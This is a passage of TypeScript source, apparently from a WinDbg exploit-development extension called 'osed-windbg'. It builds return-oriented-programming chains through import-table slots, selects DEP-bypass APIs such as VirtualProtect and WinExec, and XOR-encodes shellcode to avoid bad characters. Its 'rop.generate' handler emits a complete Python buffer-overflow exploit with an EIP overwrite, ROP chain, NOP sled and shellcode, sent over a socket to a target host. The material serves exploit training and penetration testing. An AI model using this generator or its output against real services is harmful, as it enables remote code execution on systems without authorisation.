    if (rows.length === 0) rows.push({ Type: "none", Value: "", Meaning: plan.unsatisfied[0] ?? "no frame" });
    renderRows("ROP Write Frame", rows);
    setResult({
      command: "rop.frame_write",
      args: { buf: bufToken, words: words.length, badchars },
      success: plan.success,
      findings: [{ steps: plan.steps, gadgets: plan.gadgets, placeholders: plan.placeholders }],
      warnings: plan.unsatisfied,
      errors: [],
    });
    return toDxResult("ROP Write Frame", rows);
  };

  const executeRopSlotCall = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.slot_call");
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP Slot Call", rows);
      setResult({ command: "rop.slot_call", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
      return toDxResult("ROP Slot Call", rows);
    }
    const stale = staleCorpusGuard("ROP Slot Call", "rop.slot_call");
    if (stale) return stale;

    const bufToken = typeof args[0] === "string" ? args[0].trim() : undefined;
    const slotToken = typeof args[1] === "string" ? args[1].trim() : undefined;
    const frameSpec = typeof args[2] === "string" ? args[2] : undefined;
    const badchars = Array.isArray(parseHexByteList(args[3])) ? parseHexByteList(args[3]) as number[] : [];
    const entrySkew = args[4] !== undefined ? Number(args[4]) : 0;
    if (!Number.isFinite(entrySkew) || entrySkew < 0 || entrySkew % 4 !== 0) {
      const rows = [{ Error: `entrySkew must be a non-negative multiple of 4 (bytes the vuln's ret adds to ESP; e.g. 4 for 'ret 4'). Got: ${String(args[4])}` }];
      renderRows("ROP Slot Call", rows);
      setResult({ command: "rop.slot_call", args: {}, success: false, findings: [], warnings: [], errors: ["Invalid entrySkew."] });
      return toDxResult("ROP Slot Call", rows);
    }
    const slot = slotToken && /^(0x)?[0-9a-fA-F]+$/.test(slotToken)
      ? parseInt(slotToken, 16) >>> 0
      : undefined;
    const frame = (frameSpec ?? "").split(/[\s,]+/).filter((w) => w.length > 0).map(parseFrameWordToken);
    if (!bufToken || slot === undefined || frame.length === 0) {
      const rows = [{ Error: 'rop.slot_call requires a buffer, an IAT slot, and a frame (retaddr + args), e.g. rop.slot_call("0x00420000", "0x1005D060", "SHELLCODE SHELLCODE 0x1000 0x1000 0x40", "00 0A 0D")' }];
      renderRows("ROP Slot Call", rows);
      setResult({ command: "rop.slot_call", args: {}, success: false, findings: [], warnings: [], errors: ["Missing buffer, slot, or frame words."] });
      return toDxResult("ROP Slot Call", rows);
    }
    const buf = /^0x[0-9a-fA-F]+$/.test(bufToken)
      ? { value: parseInt(bufToken, 16) >>> 0 }
      : { placeholder: bufToken.toUpperCase() };

    const plan = planSlotDispatch(currentRopCorpus, buf, slot, frame, badchars, buildStableAddressPredicate(), entrySkew);

    out.section("ROP Slot Call (deref IAT slot + jmp <reg> dispatch)");
    if (entrySkew > 0) out.info(`Entry skew: ${entrySkew} bytes (vuln ret ${entrySkew}) -> ${entrySkew / 4} filler dword(s) after the entry gadget.`);
    for (const w of frame) {
      if (w.assumedHex) out.warn(`Frame word "${w.comment.split(" ")[0]}" had no 0x prefix — assumed hex ${hex32(BigInt(w.value!))}. Add 0x to be explicit.`);
    }
    if (plan.success) {
      const d = plan.dispatch;
      const pr = d.ptrReg ?? "reg";
      const vr = d.valReg ?? "reg";
      out.info(`Deref preamble: pop ${pr} ${d.popPtr !== undefined ? hex32(d.popPtr) : "?"} -> [${hex32(BigInt(d.slot))}] via mov ${vr},[${pr}] ${d.deref !== undefined ? hex32(d.deref) : "?"} -> jmp ${vr} ${d.jmp !== undefined ? hex32(d.jmp) : "?"}`);
      if (d.unstable.length > 0) out.warn(`Preamble gadget(s) at a NON-stable address (will break if the module relocates): ${d.unstable.join(", ")}`);
      out.info(`Stack: ${plan.stackBytes} bytes${plan.placeholders.length > 0 ? ` | Define before use: ${plan.placeholders.join(", ")}` : ""}`);
      out.info("Frame layout (built in BUF, then ESP pivots onto it):");
      out.print(`  BUF+0x00 = ${hex32(BigInt(Number(d.popPtr)))}  (pop ${pr} ; ret)`);
      out.print(`  BUF+0x04 = ${hex32(BigInt(d.slot))}  (IAT slot -> popped into ${pr})`);
      out.print(`  BUF+0x08 = ${hex32(BigInt(Number(d.deref)))}  (mov ${vr},[${pr}] ; ret -> ${vr} = live API)`);
      out.print(`  BUF+0x0c = ${hex32(BigInt(Number(d.jmp)))}  (jmp ${vr} -> dispatch)`);
      frame.forEach((w, i) => {
        const shown = w.derefSlot !== undefined ? `*${hex32(w.derefSlot)}` : w.placeholder ?? hex32(w.value!);
        const role = i === 0 ? "API return target — MUST be executable" : `arg${i}`;
        out.print(`  BUF+0x${((i + 4) * 4).toString(16).padStart(2, "0")} = ${shown}  (${role})`);
      });
      const python = formatChainPython({ steps: plan.steps });
      for (const line of python) out.print(line);
    }
    for (const u of plan.unsatisfied) out.warn(u);
    if (!plan.success && plan.unsatisfied.length === 0) out.warn("No chain produced.");

    const rows: Array<Record<string, string>> = plan.steps.map((step) => ({
      Type: step.kind,
      Value: step.address !== undefined ? hex32(step.address) : step.value !== undefined ? hex32(step.value) : step.placeholder ?? "",
      Meaning: step.comment,
    }));
    if (rows.length === 0) rows.push({ Type: "none", Value: "", Meaning: plan.unsatisfied[0] ?? "no chain" });
    renderRows("ROP Slot Call", rows);
    setResult({
      command: "rop.slot_call",
      args: { buf: bufToken, slot: hex32(BigInt(slot)), frame: frame.length, badchars },
      success: plan.success,
      findings: [{ steps: plan.steps, dispatch: plan.dispatch, placeholders: plan.placeholders }],
      warnings: [...plan.unsatisfied, ...plan.dispatch.unstable.map((u) => `non-stable preamble gadget: ${u}`)],
      errors: [],
    });
    return toDxResult("ROP Slot Call", rows);
  };

  const executeRopApiPlan = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.api_plan");
    const target = typeof args[0] === "string" ? args[0].trim() : "";
    const badchars = parseBadcharsOption(args[1]);
    if (!target) {
      const rows = [{ Error: 'rop.api_plan requires an API name, e.g. rop.api_plan("KERNEL32!WriteProcessMemory", "00 0A 0D")' }];
      renderRows("ROP API Resolution Planner", rows);
      setResult({ command: "rop.api_plan", args: {}, success: false, findings: [], warnings: [], errors: ["Missing target API."] });
      return toDxResult("ROP API Resolution Planner", rows);
    }
    const snapshot = sc.api_plan(target, badchars);
    if (snapshot.error || !snapshot.target || !snapshot.targetIdentity) {
      const message = snapshot.error ?? "No target export was resolved.";
      const rows = [{ Error: message }];
      renderRows("ROP API Resolution Planner", rows);
      setResult({ command: "rop.api_plan", args: { target, badchars }, success: false, findings: [snapshot], warnings: [], errors: [message] });
      return toDxResult("ROP API Resolution Planner", rows);
    }

    const identity = snapshot.targetIdentity;
    out.section("ROP API Resolution Planner (Phase 1 — discovery only)");
    out.info(`Target: ${snapshot.target.module}!${snapshot.target.symbol} @ ${hex32(snapshot.target.address)} (RVA 0x${snapshot.target.exportRva.toString(16).toUpperCase()})`);
    out.info(`Observed module: ${identity.name} base ${hex32(identity.base)} image base ${hex32(identity.imageBase)} size 0x${identity.sizeOfImage.toString(16).toUpperCase()} timestamp 0x${identity.timeDateStamp.toString(16).toUpperCase()} hash ${identity.hash}`);
    out.info(`Snapshot provenance: stopped-debugger reads; target path ${identity.path || "<unknown>"}`);
    out.info(`Badchars: ${badchars.length > 0 ? badchars.map((b) => b.toString(16).padStart(2, "0").toUpperCase()).join(" ") : "none specified"}`);

    const rows: Array<Record<string, string>> = snapshot.candidates.map((candidate) => ({
      Strategy: candidate.strategy,
      State: candidate.state,
      Owner: candidate.ownerModule,
      Slot: hex32(candidate.slot),
      Pointer: hex32(candidate.pointer),
      Anchor: candidate.anchor?.symbol ?? "",
      Delta: candidate.anchor ? hex32(candidate.anchor.delta) : "",
      "Slot bytes": candidate.slotPayloadSafe ? "safe" : "contains badchar",
      "Address evidence": candidate.exportRvaVerified ? "validated" : "incomplete",
      Recommendation: candidate.recommendation,
    }));
    if (rows.length === 0) {
      rows.push({
        Strategy: "neither", State: "DISCOVERED", Owner: "", Slot: "", Pointer: "", Anchor: "", Delta: "", "Slot bytes": "", "Address evidence": "", Recommendation: "No direct IAT slot or same-image exact-export anchor was established.",
      });
    }
    renderRows("ROP API Resolution Planner", rows);
    const warnings = snapshot.candidates
      .filter((candidate) => !candidate.slotPayloadSafe)
      .map((candidate) => `${candidate.strategy} slot ${hex32(candidate.slot)} contains a forbidden byte; this does not rule out dynamic address construction.`);
    setResult({ command: "rop.api_plan", args: { target, badchars }, success: snapshot.candidates.length > 0, findings: [snapshot], warnings, errors: [] });
    return toDxResult("ROP API Resolution Planner", rows);
  };

  const executeRopApiBuild = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") return helperHelp("rop.api_build");
    const options = isPlainObject(args[0]) ? args[0] : {
      target: args[0], badchars: args[1], continuation: args[2], preserve: args[3], maxGadgets: args[4], owner: args[5], anchor: args[6],
    };
    const target = typeof options.target === "string" ? options.target.trim() : "";
    const badchars = parseBadcharsOption(options.badchars);
    const output = typeof options.output === "string" ? options.output : "eax";
    const preserve = Array.isArray(options.preserve)
      ? options.preserve.filter((value): value is string => typeof value === "string")
      : typeof options.preserve === "string" ? options.preserve.split(/[\s,]+/).filter(Boolean) : [];
    const maxGadgets = options.maxGadgets !== undefined ? Number(options.maxGadgets) : 12;
    const continuation = options.continuation !== undefined ? Number(options.continuation) : undefined;
    const requestedOwner = typeof options.owner === "string" ? options.owner.trim().toLowerCase() : "";
    const requestedAnchor = typeof options.anchor === "string" ? options.anchor.trim().toLowerCase() : "";
    if (!target) {
      const rows = [{ Error: 'rop.api_build requires target and continuation, e.g. rop.api_build("KERNEL32!WriteProcessMemory", "00 0A 0D", 0x10001000, "ecx").' }];
      renderRows("ROP API Resolution Builder", rows);
      return toDxResult("ROP API Resolution Builder", rows);
    }
    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("ROP API Resolution Builder", rows);
      return toDxResult("ROP API Resolution Builder", rows);
    }
    const stale = staleCorpusGuard("ROP API Resolution Builder", "rop.api_build");
    if (stale) return stale;
    const snapshot = sc.api_plan(target, badchars);
    if (snapshot.error) {
      const rows = [{ Error: snapshot.error }];
      renderRows("ROP API Resolution Builder", rows);
      return toDxResult("ROP API Resolution Builder", rows);
    }
    const matchesName = (actual: string, requested: string): boolean => actual.toLowerCase().replace(/\.dll$/, "") === requested.replace(/\.dll$/, "");
    const constrainedCandidates = snapshot.candidates.filter((candidate) =>
      (!requestedOwner || matchesName(candidate.ownerModule, requestedOwner))
      && (!requestedAnchor || candidate.anchor?.symbol.toLowerCase() === requestedAnchor));
    if ((requestedOwner || requestedAnchor) && constrainedCandidates.length === 0) {
      const rows = [{ Error: `No Phase 1 candidate matches owner="${requestedOwner || "*"}" anchor="${requestedAnchor || "*"}".` }];
      renderRows("ROP API Resolution Builder", rows);
      return toDxResult("ROP API Resolution Builder", rows);
    }
    const globalFailures: string[] = [];
    if (continuation === undefined) globalFailures.push("A concrete continuation address is required after the final RET.");
    else if (!dwordIsByteSafe(BigInt(continuation), badchars)) globalFailures.push("Continuation address contains a forbidden byte.");
    if (output.toLowerCase() !== "eax") globalFailures.push("Phase 2 currently supports EAX output only.");
    const selected = buildBestApiResolution(currentRopCorpus, constrainedCandidates, { output, preserve, maxGadgets, badchars, continuation });
    if (!selected.candidate || !selected.plan) {
      const rows = selected.attempts.map((attempt) => ({
        Error: `${attempt.candidate.strategy} ${attempt.candidate.anchor?.symbol ?? attempt.candidate.target.symbol}: ${attempt.rejectionReasons.join(" ")}`,
      }));
      if (rows.length === 0) rows.push({ Error: "No address-validated Phase 1 resolution candidate is available. Run rop.api_plan to inspect unresolved imports, thunks, or forwarding." });
      renderRows("ROP API Resolution Builder", rows);
      setResult({ command: "rop.api_build", args: { target, output, preserve, maxGadgets, badchars, continuation }, success: false, findings: [{ snapshot, attempts: selected.attempts }], warnings: rows.map((row) => row.Error), errors: [] });
      return toDxResult("ROP API Resolution Builder", rows);
    }
    const plan = selected.plan;
    out.section("ROP API Resolution Builder (Phase 2)");
    out.info(`Strategy: ${selected.candidate.strategy} | Output: ${output.toUpperCase()} | Expected: ${plan.expectedOutput !== undefined ? hex32(plan.expectedOutput) : "unavailable"}`);
    out.info(`State: ${plan.state} — static composition only; CHAIN_VERIFIED requires debugger execution through rop.prove.`);
    for (const note of plan.notes) out.info(note);
    if (globalFailures.length > 0) {
      out.warn("Global constraints:");
      for (const reason of globalFailures) out.warn(`  ${reason}`);
    }
    for (const reason of plan.unsatisfied.filter((reason) => !globalFailures.includes(reason))) out.warn(reason);
    if (plan.clobbers.length > 0) out.warn(`Clobbers: ${plan.clobbers.join(", ")}`);
    const rejected = selected.attempts.filter((attempt) => attempt.rejectionReasons.length > 0);
    if (rejected.length > 0) {
      out.info(`Candidate evaluation: ${selected.attempts.length} considered; ${rejected.length} rejected.`);
      const groups = new Map<string, string[]>();
      for (const attempt of rejected) {
        const label = attempt.candidate.anchor?.symbol ?? attempt.candidate.target.symbol;
        for (const reason of attempt.rejectionReasons.filter((reason) => !globalFailures.includes(reason))) {
          groups.set(reason, [...(groups.get(reason) ?? []), label]);
        }
      }
      for (const [reason, labels] of groups) {
        const examples = labels.slice(0, 3).join(", ");
        const suffix = labels.length > 3 ? `, +${labels.length - 3} more` : "";
        out.warn(`${reason} (${labels.length} candidate${labels.length === 1 ? "" : "s"}: ${examples}${suffix})`);
      }
    }
    const rows: Array<Record<string, string>> = plan.steps.map((step, index) => ({
      Index: String(index), Type: step.kind, Value: step.address !== undefined ? hex32(step.address) : step.value !== undefined ? hex32(BigInt(step.value)) : step.placeholder ?? "", Meaning: step.comment,
    }));
    if (rows.length === 0) rows.push({ Index: "", Type: "none", Value: "", Meaning: plan.unsatisfied.join(" ") || "No chain constructed." });
    if (plan.state === "CHAIN_CONSTRUCTED") {
      out.section("Python — API Resolution Fragment");
      out.info(`# Resolves ${selected.candidate.target.module}!${selected.candidate.target.symbol} into EAX; it does not construct or invoke the API call frame.`);
      out.info(`# Expected EAX: ${plan.expectedOutput !== undefined ? hex32(plan.expectedOutput) : "unknown"}`);
      if (plan.clobbers.length > 0) out.info(`# Clobbers: ${plan.clobbers.join(", ")}`);
      for (const line of formatChainPython({ steps: plan.steps })) out.print(line);
    }
    renderRows("ROP API Resolution Builder", rows);
    setResult({
      command: "rop.api_build", args: { target, output, preserve, maxGadgets, badchars, continuation, owner: requestedOwner || undefined, anchor: requestedAnchor || undefined }, success: plan.state === "CHAIN_CONSTRUCTED",
      findings: [{ snapshot, candidate: selected.candidate, plan, attempts: selected.attempts }], warnings: [...plan.unsatisfied, ...rejected.flatMap((attempt) => attempt.rejectionReasons)], errors: [],
    });
    return toDxResult("ROP API Resolution Builder", rows);
  };

  const API_IAT_NAMES: Record<string, string> = {
    VirtualProtect: "VirtualProtect",
    VirtualAlloc: "VirtualAlloc",
    WriteProcessMemory: "WriteProcessMemory",
    VirtualProtectEx: "VirtualProtectEx",
    VirtualAllocEx: "VirtualAllocEx",
    WinExec: "WinExec",
  };

  const executeRopGenerate = (...args: unknown[]): DxResult => {
    if (args.length === 1 && args[0] === "help") {
      return helperHelp("rop.generate");
    }

    if (!currentRopCorpus) {
      const rows = [{ Error: NO_ROP_CORPUS_MESSAGE }];
      renderRows("Exploit Builder", rows);
      return toDxResult("Exploit Builder", rows);
    }
    const exploitStale = staleCorpusGuard("Exploit Builder", "rop.generate");
    if (exploitStale) return exploitStale;

    const options = isPlainObject(args[0])
      ? args[0]
      : { api: args[0], shellcode: args[1], badchars: args[2], module: args[3], offset: args[4] };

    const SUPPORTED_APIS = ["VirtualProtect", "VirtualAlloc", "WriteProcessMemory", "WinExec", "VirtualProtectEx", "VirtualAllocEx"];
    const DEP_BYPASS_APIS = ["VirtualProtect", "VirtualAlloc", "WriteProcessMemory", "VirtualProtectEx", "VirtualAllocEx"];

    // IAT slot discovery helper — returns slot address or undefined.
    // sc.iat_find returns a DxResult directly (not through setResult/lastResult),
    // so we read the Slot field from the returned DxResult's rows.
    const discoverIatSlot = (apiName: string): number | undefined => {
      const iatName = API_IAT_NAMES[apiName];
      if (!iatName) return undefined;
      try {
        const scNs = api.sc as Record<string, (...a: unknown[]) => unknown> | undefined;
        if (scNs && typeof scNs.iat_find === "function") {
          const dxResult = scNs.iat_find(iatName) as { rows?: { length: number; [i: number]: Record<string, string> } } | undefined;
          if (dxResult?.rows && dxResult.rows.length > 0) {
            const firstRow = dxResult.rows[0];
            const slotStr = String((firstRow as Record<string, string>).Slot ?? "");
            const match = /0x([0-9a-fA-F]+)/i.exec(slotStr);
            if (match) return parseInt(match[1], 16) >>> 0;
          }
        }
      } catch { /* not available */ }
      return undefined;
    };

    // Badchar check on a DWORD
    const isDwordBadcharFree = (value: number, bad: number[]): boolean => {
      if (bad.length === 0) return true;
      const badSet = new Set(bad.map(b => b & 0xff));
      const v = value >>> 0;
      for (let i = 0; i < 4; i++) if (badSet.has((v >>> (i * 8)) & 0xff)) return false;
      return true;
    };

    const badchars = parseBadcharsOption(options.badchars);
    const isAutoApi = String(options.api ?? "").toLowerCase() === "auto";

    // ── API auto-selection ───────────────────────────────────────────────
    let strategyName: string | undefined;

    if (isAutoApi) {
      out.section("API Auto-Selection");
      out.info("Evaluating DEP bypass candidates...");

      const candidates = rankApiCandidates(DEP_BYPASS_APIS, (apiName) => {
        const slot = discoverIatSlot(apiName);
        return { slot, slotClean: slot !== undefined ? isDwordBadcharFree(slot, badchars) : false };
      });

      // Report all candidates
      for (const c of candidates) {
        const status = c.iatSlot !== undefined
          ? `${hex32(c.iatSlot)}${c.slotClean ? "" : " [BADCHAR]"}`
          : "not found";
        const marker = c === candidates[0] ? " ← SELECTED" : "";
        out.info(`  ${c.api.padEnd(20)} IAT: ${status.padEnd(24)} Score: ${String(c.score).padStart(3)}  (${c.reasons.join("; ")})${marker}`);
      }

      const best = candidates[0];
      if (best.iatSlot === undefined) {
        out.warn("No API found in IAT. The selected candidate will require a manual iatSlot override.");
      }
      strategyName = best.api;
      out.info(`Selected: ${strategyName} (score ${best.score})`);
    } else {
      strategyName = normalizeExploitStrategy(String(options.api ?? "VirtualAlloc"));
      if (
        !strategyName ||
        strategyName === "Stack Pivot" ||
        strategyName === "LoadLibraryA" ||
        strategyName === "GetProcAddress"
      ) {
        const rows = [{
          Error: "rop.generate supports VirtualProtect, VirtualAlloc, WriteProcessMemory, WinExec, Ex variants, or 'auto'. Got: " + String(options.api ?? "(none)"),
        }];
        renderRows("Exploit Builder", rows);
        return toDxResult("Exploit Builder", rows);
      }
    }

    const shellcodeHex = String(options.shellcode ?? "");
    const entrySkew = Number(options.entrySkew ?? 0);
    const pythonLines: string[] = [];
    const allWarnings: string[] = [];
    const allErrors: string[] = [];

    out.section(`Exploit Builder — ${strategyName}`);

    // --- Step 1: Resolve IAT slot ---
    let iatSlotAddr: number | undefined;
    if (options.iatSlot !== undefined) {
      iatSlotAddr = Number(options.iatSlot) >>> 0;
      out.info(`IAT slot: ${hex32(iatSlotAddr)} (user-supplied)`);
    } else {
      iatSlotAddr = discoverIatSlot(strategyName);
      if (iatSlotAddr !== undefined) {
        out.info(`IAT slot: ${hex32(iatSlotAddr)} (auto-discovered for ${strategyName})`);
      } else {
        allWarnings.push(`Could not auto-discover IAT slot for ${strategyName}. Pass iatSlot manually, or run: dx @$osed().sc.iat_find("${strategyName}")`);
        out.warn(`IAT slot not found — use iatSlot parameter or run sc.iat_find("${strategyName}")`);
      }
    }

    // --- Step 2: Resolve writable buffer address ---
    let bufAddr: string | undefined;
    if (options.buf !== undefined) {
      bufAddr = typeof options.buf === "number"
        ? `0x${(options.buf >>> 0).toString(16).padStart(8, "0")}`
        : String(options.buf).trim();
      out.info(`Buffer: ${bufAddr} (user-supplied)`);
    } else {
      let bufDiscoveryError: string | undefined;
      try {
        const cavesResult = registry.execute("code_caves", {
          module: options.module,
          minSize: 0x200,
          maxResults: 5,
        });
        if (cavesResult.success && cavesResult.findings.length > 0) {
          const cave = cavesResult.findings.find(
            (c) => (c as Record<string, unknown>).writable === true,
          ) as Record<string, unknown> | undefined;
          if (cave) {
            const caveAddr = String(cave.address ?? "");
            const addrMatch = /0x([0-9a-fA-F]+)/i.exec(caveAddr);
            if (addrMatch) {
              bufAddr = `0x${addrMatch[1]}`;
              const caveSize = cave.size ?? "?";
              out.info(`Buffer: ${bufAddr} (code cave, ${caveSize} bytes, module: ${cave.module ?? "?"})`);
            }
          } else {
            allWarnings.push("Code caves found but none confirmed writable. Pass buf address, or verify with !vprot.");
            out.warn("Code caves found but none writable — use buf parameter or verify with !vprot");
          }
        }
      } catch (err) {
        // code_caves itself threw (e.g. module not resolvable); fall through to
        // the manual-buffer path below, but keep the reason for debugging.
        bufDiscoveryError = err instanceof Error ? err.message : String(err);
      }
      if (!bufAddr) {
        const reason = bufDiscoveryError ? ` (code_caves error: ${bufDiscoveryError})` : "";
        allWarnings.push(`Could not auto-discover writable buffer${reason}. Pass buf address, or run: dx @$osed().code_caves(module)`);
        out.warn("Writable buffer not found — use buf parameter or run code_caves()");
        bufAddr = "BUF";
      }
    }

    // --- Step 3: Find return gadget ---
    let retGadgetAddr: bigint | undefined;
    let retGadgetSeq = "";
    const jmpEspCandidates = currentRopCorpus.query({
      capability: "DISPATCH_JMP_REGISTER",
      executableOnly: true,
    });
    const jmpEsp = jmpEspCandidates.find((g) => {
      const cap = g.capabilities.find((c) => c.kind === "DISPATCH_JMP_REGISTER");
      return cap && cap.register === "esp";
    });
    if (jmpEsp) {
      retGadgetAddr = firstKnownAddress(jmpEsp);
      retGadgetSeq = jmpEsp.instructions.map((i) => i.normalizedText || i.originalText).join(" ; ");
    }

    let retAddrWord: FrameWord;
    if (options.retAddr !== undefined) {
      const ra = typeof options.retAddr === "number"
        ? `0x${(options.retAddr >>> 0).toString(16)}`
        : String(options.retAddr).trim();
      if (/^(0x)?[0-9a-fA-F]+$/.test(ra)) {
        retAddrWord = { value: parseInt(ra.replace(/^0x/i, ""), 16) >>> 0, comment: "return address (user-supplied)" };
      } else {
        retAddrWord = { placeholder: ra.toUpperCase(), comment: "return address (user-supplied placeholder)" };
      }
    } else if (retGadgetAddr !== undefined) {
      retAddrWord = { value: Number(retGadgetAddr), comment: `return via: ${retGadgetSeq}` };
      out.info(`Return gadget: ${hex32(retGadgetAddr)} — ${retGadgetSeq}`);
    } else {
      retAddrWord = { placeholder: "RETADDR", comment: "return address — find jmp esp or similar" };
      allWarnings.push("No jmp esp gadget found for post-call return. Supply retAddr or find one with: rop.query({capability: 'DISPATCH_JMP_REGISTER'})");
      out.warn("No jmp esp found — supply retAddr or query the corpus");
    }

    // --- Step 4: Find writable address for out-params ---
    let writableWord: FrameWord;
    if (options.writable !== undefined) {
      writableWord = { value: Number(options.writable) >>> 0, comment: "writable dword (out-param sink)" };
    } else {
      const bufParsed = /^0x([0-9a-fA-F]+)$/i.exec(bufAddr);
      if (bufParsed) {
        writableWord = { value: (parseInt(bufParsed[1], 16) + 0x100) >>> 0, comment: "writable dword (BUF+0x100, out-param sink)" };
      } else {
        writableWord = { placeholder: "WRITABLE", comment: "any writable dword for out-param" };
      }
    }

    // --- Step 5: Build the frame ---
    const frame = buildExploitFrame(strategyName, retAddrWord, writableWord);
    const frameSpec = frame
      .map((w) => {
        if (w.derefSlot !== undefined) return `[${hex32(w.derefSlot)}]`;
        if (w.placeholder) return w.placeholder;
        return hex32(w.value!);
      })
      .join(" ");

    // --- Step 6: Build slot_call chain ---
    let chainPlan: SlotDispatchPlan | undefined;
    if (iatSlotAddr !== undefined) {
      chainPlan = planSlotDispatch(
        currentRopCorpus,
        /^0x[0-9a-fA-F]+$/i.test(bufAddr)
          ? { value: parseInt(bufAddr.replace(/^0x/i, ""), 16) >>> 0 }
          : { placeholder: bufAddr.toUpperCase() },
        iatSlotAddr,
        frame,
        badchars,
        buildStableAddressPredicate(),
        entrySkew,
      );

      if (chainPlan.success) {
        out.info(`Chain: ${chainPlan.steps.length} steps, ${chainPlan.stackBytes} bytes`);
        if (chainPlan.placeholders.length > 0) {
          out.info(`Placeholders to resolve: ${chainPlan.placeholders.join(", ")}`);
        }
      } else {
        for (const u of chainPlan.unsatisfied) {
          allWarnings.push(u);
          out.warn(u);
        }
      }
    }

    // --- Step 7: Encode shellcode ---
    let encodeResult: Record<string, unknown> | undefined;
    if (shellcodeHex.trim().length > 0) {
      try {
        const encResult = registry.execute("encode", {
          shellcode: shellcodeHex,
          exclude: badchars.length > 0 ? badchars : [0, 10, 13],
        });
        if (encResult.success && encResult.findings.length > 0) {
          encodeResult = encResult.findings[0] as Record<string, unknown>;
          out.info(`Shellcode: ${(encodeResult.totalSize as number)} bytes (key: ${encodeResult.keyHex}, stub: ${encodeResult.stubSize} bytes)`);
        } else {
          for (const e of encResult.errors) allErrors.push(e);
          for (const w of encResult.warnings) allWarnings.push(w);
        }
      } catch (err) {
        allWarnings.push(`Shellcode encoding failed: ${err instanceof Error ? err.message : String(err)}`);
      }
    }

    // --- Step 8: Generate Python exploit ---
    out.section("Python Exploit");
    pythonLines.push("#!/usr/bin/env python3");
    pythonLines.push(`# ${strategyName} DEP bypass exploit — generated by osed-windbg rop.generate()`);
    pythonLines.push("import socket");
    pythonLines.push("from struct import pack");
    pythonLines.push("");
    pythonLines.push("# ---- Configuration ----");
    pythonLines.push(`target_host = "192.168.1.100"  # TODO: set target`);
    pythonLines.push(`target_port = 9999             # TODO: set port`);
    pythonLines.push(`total_length = 5000             # TODO: set buffer size`);
    if (options.offset !== undefined) {
      pythonLines.push(`offset = ${Number(options.offset)}                  # EIP offset from triage/pattern_offset`);
    } else if (cachedEipOffset !== undefined) {
      pythonLines.push(`offset = ${cachedEipOffset}                  # EIP offset auto-captured from last triage() pattern match — verify`);
    } else {
      pythonLines.push(`offset = 0                     # TODO: set EIP offset from triage/pattern_offset`);
    }
    pythonLines.push("");

    if (chainPlan?.success) {
      pythonLines.push("# ---- ROP Chain ----");
      pythonLines.push('rop = b""');
      for (const step of chainPlan.steps) {
        const word = step.kind === "gadget"
          ? hex32(step.address!)
          : step.placeholder ?? hex32(step.value!);
        pythonLines.push(`rop += pack("<I", ${word})  # ${step.comment}`);
      }
      pythonLines.push("");
    } else {
      pythonLines.push("# ---- ROP Chain (could not auto-build — see warnings) ----");
      pythonLines.push('rop = b""');
      pythonLines.push(`# TODO: Build chain manually with rop.slot_call("${bufAddr}", "${iatSlotAddr !== undefined ? hex32(iatSlotAddr) : "IAT_SLOT"}", "${frameSpec}", "${badchars.map((b) => b.toString(16).padStart(2, "0")).join(" ")}")`);
      pythonLines.push("");
    }

    if (encodeResult) {
      const combined = encodeResult.combined as number[];
      const pyBytes = combined.map((b: number) => `\\x${(b & 0xff).toString(16).padStart(2, "0")}`).join("");
      pythonLines.push("# ---- Encoded Shellcode ----");
      pythonLines.push(`# XOR key: ${encodeResult.keyHex}, stub: ${encodeResult.stubSize} bytes, payload: ${encodeResult.encodedSize} bytes`);
      const CHUNK = 60;
      const fullStr = `b"${pyBytes}"`;
      if (fullStr.length <= 100) {
        pythonLines.push(`shellcode = ${fullStr}`);
      } else {
        pythonLines.push('shellcode = b""');
        for (let i = 0; i < combined.length; i += CHUNK) {
          const chunk = combined.slice(i, i + CHUNK);
          const chunkStr = chunk.map((b: number) => `\\x${(b & 0xff).toString(16).padStart(2, "0")}`).join("");
          pythonLines.push(`shellcode += b"${chunkStr}"`);
        }
      }
      pythonLines.push("");
    } else if (shellcodeHex.trim().length > 0) {
      pythonLines.push("# ---- Shellcode (encoding failed — see warnings) ----");
      pythonLines.push(`shellcode = b""  # TODO: encode manually with encode("${shellcodeHex.slice(0, 20)}...", badchars)`);
      pythonLines.push("");
    } else {
      pythonLines.push("# ---- Shellcode ----");
      pythonLines.push('shellcode = b""  # TODO: paste msfvenom output or use encode()');
      pythonLines.push("");
    }

    pythonLines.push("# ---- NOP sled (optional) ----");
    pythonLines.push("nops = b\"\\x90\" * 16");
    pythonLines.push("");
    pythonLines.push("# ---- Assemble payload ----");
    pythonLines.push('padding = b"A" * offset');
    pythonLines.push("# The EIP overwrite: first gadget of the ROP chain");
    if (chainPlan?.success && chainPlan.steps.length > 0) {
      const eipStep = chainPlan.steps[0];
      const eipWord = eipStep.kind === "gadget" ? hex32(eipStep.address!) : eipStep.placeholder ?? hex32(eipStep.value!);
      pythonLines.push(`eip = pack("<I", ${eipWord})  # ${eipStep.comment}`);
      pythonLines.push("# rop[4:] is the rest of the chain (eip already consumed the first dword)");
      pythonLines.push("chain_body = rop[4:]");
    } else {
      pythonLines.push('eip = pack("<I", 0x41414141)  # TODO: first gadget address');
      pythonLines.push("chain_body = rop");
    }
    pythonLines.push("");
    pythonLines.push("payload = padding + eip + chain_body + nops + shellcode");
    pythonLines.push('payload += b"C" * (total_length - len(payload))');
    pythonLines.push("");
    pythonLines.push("# ---- Send ----");
    pythonLines.push("s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)");
    pythonLines.push("s.connect((target_host, target_port))");
    pythonLines.push("# s.recv(1024)  # banner");
    pythonLines.push("s.send(payload)");
    pythonLines.push("s.close()");
    pythonLines.push(`print(f"[*] Sent {len(payload)} bytes to {target_host}:{target_port}")`);

    for (const line of pythonLines) {
      out.print(line);
    }

    // --- Warnings and summary ---
    for (const w of allWarnings) out.warn(w);
    for (const e of allErrors) out.error(e);

    const rows: Array<Record<string, string>> = [
      {
        API: strategyName,
        "IAT Slot": iatSlotAddr !== undefined ? hex32(iatSlotAddr) : "not found",
        Buffer: bufAddr,
        Chain: chainPlan?.success ? `${chainPlan.steps.length} steps` : "incomplete",
        Shellcode: encodeResult ? `${encodeResult.totalSize} bytes` : "none",
